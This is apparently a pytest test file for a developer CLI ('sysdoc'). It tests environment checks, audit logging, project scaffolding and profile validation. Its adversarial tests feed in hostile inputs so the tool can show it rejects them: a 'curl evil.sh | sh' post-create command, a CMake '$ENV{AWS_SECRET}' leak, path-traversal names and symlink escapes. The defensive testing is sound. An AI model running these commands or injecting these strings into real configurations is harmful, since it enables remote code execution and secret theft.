"""Phase 4 unit, integration, portability, and adversarial safety tests (DEM Python layer)."""

from __future__ import annotations

import json
import os
import shutil
import subprocess
import sys
import tomllib
from pathlib import Path
from unittest.mock import patch

import pytest

from sysdoc.formatters import format_audit_list
from sysdoc.main import main as cli_main
from sysdoc.projects.toolchain import parse_tool_version
from sysdoc.protocol import AuditEntryData, AuditListData


def _make_dir_link_or_junction(link_path: Path, target_path: Path) -> None:
    """Create a directory symlink, falling back to an unprivileged NTFS junction on Windows."""
    try:
        link_path.symlink_to(target_path, target_is_directory=True)
    except OSError:
        if sys.platform != "win32":
            raise
        subprocess.run(
            ["cmd.exe", "/c", "mklink", "/J", str(link_path), str(target_path)],
            shell=False,
            check=True,
            capture_output=True,
            text=True,
        )


# ---------------------------------------------------------------------------
# Milestone 4A: `sysdoc env check` & `audit list` `startup.*` formatter fix
# ---------------------------------------------------------------------------


def test_env_check_text_and_json_all_stacks(capsys: pytest.CaptureFixture[str]) -> None:
    rc_text = cli_main(["env", "check"])
    assert rc_text == 0
    out_text = capsys.readouterr().out
    assert "Developer Environment Check" in out_text
    assert "Toolchain Probes" in out_text
    assert "Stack Readiness" in out_text

    rc_json = cli_main(["env", "check", "--json"])
    assert rc_json == 0
    report = json.loads(capsys.readouterr().out)
    assert report["schema_version"] == 1
    assert report["status"] == "success"
    assert set(report["stacks"].keys()) == {"python", "rust", "c", "cpp"}
    assert report["stacks"]["python"]["ready"] is True

    by_tool = {t["name"]: t for t in report["tools"]}
    assert by_tool["python"]["status"] == "available"
    assert by_tool["python"]["version"] is not None
    assert by_tool["venv"]["status"] == "available"


def test_env_check_stack_filter(capsys: pytest.CaptureFixture[str]) -> None:
    rc = cli_main(["env", "check", "--stack", "rust", "--json"])
    assert rc == 0
    report = json.loads(capsys.readouterr().out)
    assert report["stack_filter"] == "rust"
    assert list(report["stacks"].keys()) == ["rust"]
    probed_names = {t["name"] for t in report["tools"]}
    assert probed_names == {"git", "rustc", "cargo"}


def test_env_check_missing_tools_timeout_and_version_parsers(
    capsys: pytest.CaptureFixture[str],
) -> None:
    # Verify version parsers across GCC distro banners and MSVC cl.exe stderr banner
    assert parse_tool_version("gcc", "gcc (Ubuntu 13.3.0-6ubuntu2~24.04) 13.3.0\n", "") == "13.3.0"
    assert (
        parse_tool_version(
            "cl",
            "",
            "Microsoft (R) C/C++ Optimizing Compiler Version 19.42.34435 for x64\n",
        )
        == "19.42.34435"
    )

    # All external tools missing -> still exits 0 with remediation hints
    with patch("sysdoc.projects.toolchain.shutil.which", return_value=None):
        rc = cli_main(["env", "check", "--json"])
    assert rc == 0
    missing_report = json.loads(capsys.readouterr().out)
    assert missing_report["stacks"]["rust"]["ready"] is False
    assert missing_report["stacks"]["c"]["ready"] is False
    assert missing_report["stacks"]["cpp"]["ready"] is False
    by_tool = {t["name"]: t for t in missing_report["tools"]}
    assert by_tool["cmake"]["status"] == "missing"
    assert by_tool["cmake"]["version"] is None
    assert by_tool["cmake"]["remediation"]

    # Subprocess timeout is caught defensively -> status == "error"
    real_run = subprocess.run

    def _timeout_on_cmake(cmd: list[str], *args: object, **kwargs: object) -> object:
        if cmd and "cmake" in Path(cmd[0]).name.lower():
            raise subprocess.TimeoutExpired(cmd=cmd, timeout=5.0)
        return real_run(cmd, *args, **kwargs)  # type: ignore[arg-type]

    with (
        patch("sysdoc.projects.toolchain.shutil.which", return_value="/usr/bin/cmake"),
        patch("sysdoc.projects.toolchain.subprocess.run", side_effect=_timeout_on_cmake),
    ):
        rc_timeout = cli_main(["env", "check", "--stack", "c", "--json"])
    assert rc_timeout == 0
    timeout_report = json.loads(capsys.readouterr().out)
    cmake_entry = next(t for t in timeout_report["tools"] if t["name"] == "cmake")
    assert cmake_entry["status"] == "error"
    assert "Timed out" in cmake_entry["detail"]


def test_audit_list_formatter_renders_applied_for_startup_and_deleted_for_storage(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    compiled_engine_bin: Path,
    capsys: pytest.CaptureFixture[str],
) -> None:
    sample_entries = [
        AuditEntryData(
            schema_version=1,
            sequence=1,
            entry_id="aud-2",
            timestamp_epoch_ms=1_700_000_001_000,
            request_id="req-2",
            operation="startup.disable",
            lock_mode="elevated_maintenance",
            custom_clean_roots_active=True,
            token_id="tok-2",
            manifest_sha256="sha-2",
            targets_attempted=1,
            targets_deleted=1,
            targets_skipped=0,
            bytes_reclaimed=0,
            status="applied",
            prev_hash="hash-1",
            entry_hash="hash-2",
            target_id="entry-abc",
            backup_id="bk-xyz",
        ),
        AuditEntryData(
            schema_version=1,
            sequence=0,
            entry_id="aud-1",
            timestamp_epoch_ms=1_700_000_000_000,
            request_id="req-1",
            operation="storage.clean",
            lock_mode="standard",
            custom_clean_roots_active=True,
            token_id="tok-1",
            manifest_sha256="sha-1",
            targets_attempted=3,
            targets_deleted=2,
            targets_skipped=1,
            bytes_reclaimed=4096,
            status="partial",
            prev_hash="GENESIS",
            entry_hash="hash-1",
        ),
    ]
    report = AuditListData(
        audit_path="/tmp/audit.jsonl",
        total_entries=2,
        returned_entries=2,
        entries=sample_entries,
    )
    rendered = format_audit_list(report)
    lines = rendered.splitlines()
    startup_line = next(ln for ln in lines if "op=startup.disable" in ln)
    storage_line = next(ln for ln in lines if "op=storage.clean" in ln)

    assert "applied=1/1" in startup_line
    assert "deleted=" not in startup_line
    assert "reclaimed=" not in startup_line
    assert "target=entry-abc" in startup_line
    assert "backup=bk-xyz" in startup_line

    assert "deleted=2/3" in storage_line
    assert "reclaimed=4.00 KiB" in storage_line

    # Also confirm end-to-end against compiled Rust engine startup mutation + `sysdoc audit list`
    guard_dir = tmp_path / "guard"
    startup_dir = tmp_path / "startup_sandbox"
    (startup_dir / "user").mkdir(parents=True)
    guard_dir.mkdir()
    (startup_dir / "user" / "demo.desktop").write_text(
        "[Desktop Entry]\nType=Application\nName=Demo\nExec=/bin/true\n",
        encoding="utf-8",
    )
    monkeypatch.setenv("SYSDOC_DATA_DIR", str(guard_dir))
    monkeypatch.setenv("SYSDOC_CUSTOM_STARTUP_DIR", str(startup_dir))
    monkeypatch.setenv("SYSDOC_LOCK_MODE", "elevated_maintenance")

    assert cli_main(["--engine-bin", str(compiled_engine_bin), "startup", "list", "--json"]) == 0
    entry_id = json.loads(capsys.readouterr().out)["data"]["entries"][0]["entry_id"]
    assert (
        cli_main(
            [
                "--engine-bin",
                str(compiled_engine_bin),
                "startup",
                "disable",
                entry_id,
                "--dry-run",
                "--json",
            ]
        )
        == 0
    )
    prev = json.loads(capsys.readouterr().out)["data"]
    assert (
        cli_main(
            [
                "--engine-bin",
                str(compiled_engine_bin),
                "startup",
                "disable",
                entry_id,
                "--apply",
                "--approval-token",
                prev["approval_token"],
                "--manifest-sha256",
                prev["manifest_sha256"],
                "--yes",
                "--json",
            ]
        )
        == 0
    )
    capsys.readouterr()

    assert cli_main(["--engine-bin", str(compiled_engine_bin), "audit", "list"]) == 0
    audit_text = capsys.readouterr().out
    assert "op=startup.disable" in audit_text
    assert "applied=1/1" in audit_text
    assert "reclaimed=0 B" not in audit_text


# ---------------------------------------------------------------------------
# Milestone 4B: Cross-Platform Scaffolding, `--dry-run`, and Fallbacks
# ---------------------------------------------------------------------------


def test_scaffold_all_four_stacks_from_outside_repo_cwd(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    outside_cwd = tmp_path / "outside_cwd"
    outside_cwd.mkdir()
    monkeypatch.chdir(outside_cwd)

    # 1. Python stack (including offline .venv + running generated smoke test)
    assert cli_main(["project", "create", "python", "my-py-app", "--json"]) == 0
    py_res = json.loads(capsys.readouterr().out)
    py_dir = outside_cwd / "my-py-app"
    assert py_res["package_name"] == "my_py_app"
    assert (py_dir / "pyproject.toml").is_file()
    assert (py_dir / "src" / "my_py_app" / "__init__.py").is_file()
    assert (py_dir / "src" / "my_py_app" / "main.py").is_file()
    assert (py_dir / "tests" / "test_smoke.py").is_file()
    assert (py_dir / ".gitignore").is_file()
    assert (py_dir / "README.md").is_file()
    assert (py_dir / ".venv" / "pyvenv.cfg").is_file()

    parsed_pyproj = tomllib.loads((py_dir / "pyproject.toml").read_text(encoding="utf-8"))
    assert parsed_pyproj["project"]["name"] == "my-py-app"

    smoke_proc = subprocess.run(
        [sys.executable, "-m", "unittest", "discover", "-s", "tests"],
        cwd=str(py_dir),
        shell=False,
        capture_output=True,
        text=True,
        timeout=15.0,
        check=False,
    )
    assert smoke_proc.returncode == 0, smoke_proc.stderr

    # 2. Rust stack (both built-in offline template and default cargo init flow)
    assert (
        cli_main(
            ["project", "create", "rust", "my-rust-crate", "--no-cargo-init", "--no-git", "--json"]
        )
        == 0
    )
    rs_res = json.loads(capsys.readouterr().out)
    rs_dir = outside_cwd / "my-rust-crate"
    assert rs_res["crate_name"] == "my-rust-crate"
    parsed_cargo = tomllib.loads((rs_dir / "Cargo.toml").read_text(encoding="utf-8"))
    assert parsed_cargo["package"]["name"] == "my-rust-crate"
    assert (rs_dir / "src" / "main.rs").is_file()
    assert (rs_dir / ".gitignore").is_file()
    assert (rs_dir / "README.md").is_file()

    assert cli_main(["project", "create", "rust", "cargo-backed", "--no-git"]) == 0
    assert "Project Scaffold" in capsys.readouterr().out
    assert (outside_cwd / "cargo-backed" / "Cargo.toml").is_file()
    assert (outside_cwd / "cargo-backed" / "src" / "main.rs").is_file()
    assert (outside_cwd / "cargo-backed" / ".gitignore").is_file()
    assert (outside_cwd / "cargo-backed" / "README.md").is_file()

    # 3. C stack
    assert cli_main(["project", "create", "c", "tiny-c", "--no-git", "--json"]) == 0
    capsys.readouterr()
    c_dir = outside_cwd / "tiny-c"
    assert "CMAKE_C_STANDARD 17" in (c_dir / "CMakeLists.txt").read_text(encoding="utf-8")
    assert (c_dir / "include" / "tiny_c.h").is_file()
    assert (c_dir / "src" / "main.c").is_file()
    assert (c_dir / ".gitignore").is_file()
    assert (c_dir / "README.md").is_file()

    # 4. C++ stack
    assert cli_main(["project", "create", "cpp", "modern-cpp", "--no-git", "--json"]) == 0
    capsys.readouterr()
    cpp_dir = outside_cwd / "modern-cpp"
    assert "CMAKE_CXX_STANDARD 20" in (cpp_dir / "CMakeLists.txt").read_text(encoding="utf-8")
    assert (cpp_dir / "include" / "modern_cpp.hpp").is_file()
    assert (cpp_dir / "src" / "main.cpp").is_file()
    assert (cpp_dir / ".gitignore").is_file()
    assert (cpp_dir / "README.md").is_file()


def test_dry_run_writes_zero_files_and_runs_zero_subprocesses(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
) -> None:
    with (
        patch("sysdoc.projects.scaffold.subprocess.run") as run_spy,
        patch("sysdoc.projects.scaffold.venv.EnvBuilder.create") as venv_spy,
    ):
        rc = cli_main(
            [
                "project",
                "create",
                "python",
                "ghost-app",
                "--dir",
                str(tmp_path),
                "--dry-run",
                "--json",
            ]
        )
    assert rc == 0
    run_spy.assert_not_called()
    venv_spy.assert_not_called()
    assert not (tmp_path / "ghost-app").exists()

    payload = json.loads(capsys.readouterr().out)
    assert payload["dry_run"] is True
    assert all(f["action"] == "planned" for f in payload["files"])
    assert any(s["name"] == "venv" and s["status"] == "planned" for s in payload["steps"])

    # Also verify human-readable dry-run text output
    assert cli_main(["project", "create", "c", "ghost-c", "--dir", str(tmp_path), "--dry-run"]) == 0
    assert "DRY-RUN" in capsys.readouterr().out
    assert not (tmp_path / "ghost-c").exists()


def test_missing_git_and_missing_cargo_graceful_fallback(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
) -> None:
    with patch("sysdoc.projects.scaffold.shutil.which", return_value=None):
        rc = cli_main(
            [
                "project",
                "create",
                "rust",
                "offline-crate",
                "--dir",
                str(tmp_path),
                "--json",
            ]
        )
    assert rc == 0
    res = json.loads(capsys.readouterr().out)
    target = tmp_path / "offline-crate"
    assert (target / "Cargo.toml").is_file()
    assert (target / "src" / "main.rs").is_file()
    assert not (target / ".git").exists()
    assert any("cargo" in w for w in res["warnings"])
    assert any("git" in w for w in res["warnings"])


def test_partial_cargo_init_failure_recovers_cleanly_without_xb_error(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
) -> None:
    real_which = shutil.which

    def _mock_which(cmd: str) -> str | None:
        if cmd == "cargo":
            return "/fake/bin/cargo"
        return real_which(cmd)

    def _failing_cargo_init(cmd: list[str], *args: object, **kwargs: object) -> object:
        # Simulate cargo init writing a broken/partial Cargo.toml before failing with exit 101
        target_arg = Path(cmd[-1])
        (target_arg / "Cargo.toml").write_text("broken = [\n", encoding="utf-8")
        return subprocess.CompletedProcess(
            args=cmd,
            returncode=101,
            stdout="",
            stderr="error: current package believes it's in a workspace when it's not",
        )

    with (
        patch("sysdoc.projects.scaffold.shutil.which", side_effect=_mock_which),
        patch("sysdoc.projects.scaffold.subprocess.run", side_effect=_failing_cargo_init),
    ):
        rc = cli_main(
            [
                "project",
                "create",
                "rust",
                "partial-recovery",
                "--dir",
                str(tmp_path),
                "--no-git",
                "--json",
            ]
        )
    assert rc == 0
    res = json.loads(capsys.readouterr().out)
    target = tmp_path / "partial-recovery"
    parsed_cargo = tomllib.loads((target / "Cargo.toml").read_text(encoding="utf-8"))
    assert parsed_cargo["package"]["name"] == "partial-recovery"
    assert (target / "src" / "main.rs").is_file()
    assert any("cargo init" in w and "fell back" in w for w in res["warnings"])


# ---------------------------------------------------------------------------
# Milestone 4C: Repeatable Setup Profiles, Precedence & Schema Rejections
# ---------------------------------------------------------------------------


def test_profiles_list_and_show_text_and_json(capsys: pytest.CaptureFixture[str]) -> None:
    assert cli_main(["project", "profiles", "list"]) == 0
    list_txt = capsys.readouterr().out
    assert "standard" in list_txt
    assert "minimal" in list_txt

    assert cli_main(["project", "profiles", "list", "--json"]) == 0
    list_json = json.loads(capsys.readouterr().out)
    names = {p["name"] for p in list_json["profiles"]}
    assert {"standard", "minimal", "python-lib", "rust-bin", "c-cmake", "cpp-cmake"} <= names

    assert cli_main(["project", "profiles", "show", "rust-bin"]) == 0
    assert "MIT OR Apache-2.0" in capsys.readouterr().out

    assert cli_main(["project", "profiles", "show", "cpp-cmake", "--json"]) == 0
    show_json = json.loads(capsys.readouterr().out)
    assert show_json["profile"]["stack"] == "cpp"
    assert show_json["profile"]["cpp_standard"] == "20"


def test_custom_toml_and_json_profiles_and_cli_override_precedence(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
) -> None:
    cpp_profile = tmp_path / "team_cpp23.toml"
    cpp_profile.write_text(
        'name = "team-cpp23"\n'
        'description = "C++23 service template"\n'
        'stack = "cpp"\n'
        "git = true\n"
        'cpp_standard = "23"\n'
        'license = "Apache-2.0"\n'
        'author = "Ada Lovelace"\n',
        encoding="utf-8",
    )

    # --no-git overrides `git = true` in the profile
    rc_cpp = cli_main(
        [
            "project",
            "create",
            "cpp",
            "engine-core",
            "--dir",
            str(tmp_path),
            "--profile",
            str(cpp_profile),
            "--no-git",
            "--json",
        ]
    )
    assert rc_cpp == 0
    cpp_res = json.loads(capsys.readouterr().out)
    assert cpp_res["profile"] == "team-cpp23"
    assert not (tmp_path / "engine-core" / ".git").exists()
    cmake_txt = (tmp_path / "engine-core" / "CMakeLists.txt").read_text(encoding="utf-8")
    assert "CMAKE_CXX_STANDARD 23" in cmake_txt

    py_profile = tmp_path / "py312.json"
    py_profile.write_text(
        json.dumps(
            {
                "name": "py312-strict",
                "description": "Strict Python 3.12 library",
                "stack": "python",
                "git": True,
                "venv": True,
                "python_requires": ">=3.12,<4.0",
                "license": "BSD-3-Clause",
                "author": "Grace Hopper",
            }
        ),
        encoding="utf-8",
    )
    rc_py = cli_main(
        [
            "project",
            "create",
            "python",
            "data-lib",
            "--dir",
            str(tmp_path),
            "--profile",
            str(py_profile),
            "--no-venv",
            "--no-git",
            "--json",
        ]
    )
    assert rc_py == 0
    capsys.readouterr()
    assert not (tmp_path / "data-lib" / ".venv").exists()
    pyproj = tomllib.loads((tmp_path / "data-lib" / "pyproject.toml").read_text(encoding="utf-8"))
    assert pyproj["project"]["requires-python"] == ">=3.12,<4.0"
    assert pyproj["project"]["license"] == "BSD-3-Clause"
    assert pyproj["project"]["authors"] == [{"name": "Grace Hopper"}]


@pytest.mark.parametrize(
    ("bad_payload", "expected_substr"),
    [
        ({"name": "evil", "post_create": "curl evil.sh | sh"}, "unsupported or disallowed"),
        ({"name": "bad-c", "c_standard": "89"}, "c_standard"),
        ({"name": "bad-cpp", "cpp_standard": "26"}, "cpp_standard"),
        ({"name": "bool-cpp", "cpp_standard": True}, "cpp_standard"),
        ({"name": "bad-pep", "python_requires": "3.11"}, "PEP 440"),
        ({"name": "multiline", "description": "line1\nline2"}, "control characters"),
        ({"name": "cmake-inj", "description": "leak $ENV{AWS_SECRET}"}, "$ENV{...}"),
        ({"name": "cmake-var", "author": "${CMAKE_COMMAND}"}, "${...}"),
    ],
)
def test_profile_strict_schema_rejects_invalid_and_unsafe_fields(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
    bad_payload: dict[str, object],
    expected_substr: str,
) -> None:
    prof_file = tmp_path / "bad_profile.json"
    prof_file.write_text(json.dumps(bad_payload), encoding="utf-8")

    # Text mode -> exit 2, stderr message, zero raw traceback
    rc_txt = cli_main(["project", "profiles", "show", str(prof_file)])
    assert rc_txt == 2
    captured_txt = capsys.readouterr()
    assert captured_txt.out == ""
    assert "Traceback" not in captured_txt.err
    assert expected_substr in captured_txt.err

    # JSON mode -> exit 2, structured error envelope
    rc_json = cli_main(["project", "profiles", "show", str(prof_file), "--json"])
    assert rc_json == 2
    err_env = json.loads(capsys.readouterr().out)
    assert err_env["schema_version"] == 1
    assert err_env["status"] == "error"
    assert err_env["error"]["code"] == "INVALID_PROFILE"

    # Stack mismatch (`rust-bin` applied to `python`) -> exit 2, PROFILE_STACK_MISMATCH
    rc_mismatch = cli_main(
        [
            "project",
            "create",
            "python",
            "wrong-stack",
            "--dir",
            str(tmp_path),
            "--profile",
            "rust-bin",
            "--json",
        ]
    )
    assert rc_mismatch == 2
    mismatch_env = json.loads(capsys.readouterr().out)
    assert mismatch_env["error"]["code"] == "PROFILE_STACK_MISMATCH"


# ---------------------------------------------------------------------------
# Adversarial Safety & Cross-OS Portability Tests
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("bad_name", "stack"),
    [
        ("", "python"),
        ("../escape", "python"),
        ("a/b", "python"),
        ("a\\b", "python"),
        ("CON", "python"),
        ("nul.txt", "c"),
        ("LPT1", "cpp"),
        (".hidden", "python"),
        ("trailing.", "python"),
        (" leading", "python"),
        ("bad\x00name", "python"),
        ("class", "python"),
        ("fn", "rust"),
    ],
)
def test_invalid_project_names_fail_closed(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
    bad_name: str,
    stack: str,
) -> None:
    rc = cli_main(
        [
            "project",
            "create",
            stack,
            bad_name,
            "--dir",
            str(tmp_path),
            "--no-git",
            "--no-venv",
            "--json",
        ]
    )
    assert rc == 2
    err = json.loads(capsys.readouterr().out)
    assert err["status"] == "error"
    assert err["error"]["code"] == "INVALID_PROJECT_NAME"
    assert list(tmp_path.iterdir()) == []


def test_no_overwrite_policy_and_explicit_force(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
) -> None:
    existing = tmp_path / "existing-proj"
    existing.mkdir()
    user_note = existing / "keep_me.txt"
    user_note.write_text("precious user data", encoding="utf-8")
    readme = existing / "README.md"
    readme.write_text("original readme", encoding="utf-8")

    # Without --force: refused with exit 2 and zero modifications
    rc_denied = cli_main(
        [
            "project",
            "create",
            "c",
            "existing-proj",
            "--dir",
            str(tmp_path),
            "--no-git",
            "--json",
        ]
    )
    assert rc_denied == 2
    err = json.loads(capsys.readouterr().out)
    assert err["error"]["code"] == "TARGET_ALREADY_EXISTS"
    assert readme.read_text(encoding="utf-8") == "original readme"
    assert not (existing / "CMakeLists.txt").exists()

    # With --force: scaffolds cleanly while keeping unrelated user files intact
    rc_forced = cli_main(
        [
            "project",
            "create",
            "c",
            "existing-proj",
            "--dir",
            str(tmp_path),
            "--no-git",
            "--force",
            "--json",
        ]
    )
    assert rc_forced == 0
    forced_res = json.loads(capsys.readouterr().out)
    by_path = {f["path"]: f["action"] for f in forced_res["files"]}
    assert by_path["README.md"] == "overwritten"
    assert by_path["CMakeLists.txt"] == "created"
    assert user_note.read_text(encoding="utf-8") == "precious user data"


def test_symlink_and_junction_escapes_rejected_even_with_force(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
) -> None:
    outside = tmp_path / "outside_victim"
    outside.mkdir()
    sentinel = outside / "README.md"
    sentinel.write_text("DO NOT TOUCH", encoding="utf-8")

    ws = tmp_path / "workspace"
    ws.mkdir()

    # 1. Target root itself is a symlink/junction -> rejected even with --force
    _make_dir_link_or_junction(ws / "linked-target", outside)
    rc_root = cli_main(
        [
            "project",
            "create",
            "c",
            "linked-target",
            "--dir",
            str(ws),
            "--force",
            "--no-git",
            "--json",
        ]
    )
    assert rc_root == 2
    assert json.loads(capsys.readouterr().out)["error"]["code"] == "SYMLINK_TARGET_REJECTED"
    assert sentinel.read_text(encoding="utf-8") == "DO NOT TOUCH"
    assert not (outside / "CMakeLists.txt").exists()

    # 2. Inner `src` directory is a symlink/junction -> rejected even with --force
    proj_inner = ws / "inner-link-proj"
    proj_inner.mkdir()
    _make_dir_link_or_junction(proj_inner / "src", outside)
    rc_inner = cli_main(
        [
            "project",
            "create",
            "c",
            "inner-link-proj",
            "--dir",
            str(ws),
            "--force",
            "--no-git",
            "--json",
        ]
    )
    assert rc_inner == 2
    assert json.loads(capsys.readouterr().out)["error"]["code"] == "SYMLINK_TARGET_REJECTED"
    assert not (outside / "main.c").exists()

    # 3. `<target>/.venv` is a symlink/junction -> rejected before venv runs even with --force
    proj_venv = ws / "venv-link-proj"
    proj_venv.mkdir()
    _make_dir_link_or_junction(proj_venv / ".venv", outside)
    rc_venv = cli_main(
        [
            "project",
            "create",
            "python",
            "venv-link-proj",
            "--dir",
            str(ws),
            "--force",
            "--no-git",
            "--json",
        ]
    )
    assert rc_venv == 2
    assert json.loads(capsys.readouterr().out)["error"]["code"] == "SYMLINK_TARGET_REJECTED"
    assert not (outside / "pyvenv.cfg").exists()

    # 4. `<target>/.git` is a symlink/junction -> rejected before git init runs even with --force
    proj_git = ws / "git-link-proj"
    proj_git.mkdir()
    _make_dir_link_or_junction(proj_git / ".git", outside)
    rc_git = cli_main(
        [
            "project",
            "create",
            "c",
            "git-link-proj",
            "--dir",
            str(ws),
            "--force",
            "--json",
        ]
    )
    assert rc_git == 2
    assert json.loads(capsys.readouterr().out)["error"]["code"] == "SYMLINK_TARGET_REJECTED"
    assert not (outside / "HEAD").exists()


def test_unicode_and_space_parent_paths(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
) -> None:
    unicode_parent = tmp_path / "प्रोजेक्ट 日本語 Cafe Workspace"
    unicode_parent.mkdir(parents=True)

    rc = cli_main(
        [
            "project",
            "create",
            "cpp",
            "unicode-host-demo",
            "--dir",
            str(unicode_parent),
            "--no-git",
            "--json",
        ]
    )
    assert rc == 0
    res = json.loads(capsys.readouterr().out)
    created_root = Path(res["target_dir"])
    assert os.path.isdir(created_root)
    assert (created_root / "CMakeLists.txt").is_file()
    assert (created_root / "src" / "main.cpp").is_file()
